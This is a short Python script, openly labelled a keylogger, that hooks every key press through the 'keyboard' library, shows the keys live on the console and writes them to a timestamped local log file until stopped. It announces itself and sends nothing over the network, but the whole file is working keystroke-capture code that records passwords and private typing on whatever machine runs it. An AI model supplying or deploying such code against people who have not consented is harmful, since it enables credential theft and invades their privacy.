import keyboard
import sys
import datetime

print("Starting Keylogger...\nPress CTRL + C to stop.\n")
sys.stdout.flush()

# Create a timestamped log file
File_name = f"{datetime.datetime.now().strftime('%Y-%m-%d_%H-%M-%S')}.log"

# Open file for logging
log_file = open(File_name, "a", encoding="utf-8")

def on_key(e):
    key = e.name

    # Handle special keys
    if key == "space":
        key = " "
    elif key == "enter":
        key = "\n"
    elif len(key) > 1:
        key = f"<{key}>"

    # Print live output
    print(key, end="", flush=True)

    # Write to log file
    log_file.write(key)
    log_file.flush()

# Set event hook
keyboard.on_press(on_key)

try:
    keyboard.wait()  # keep running
except KeyboardInterrupt:
    print("\n[+] Keylogger stopped")
    log_file.close()
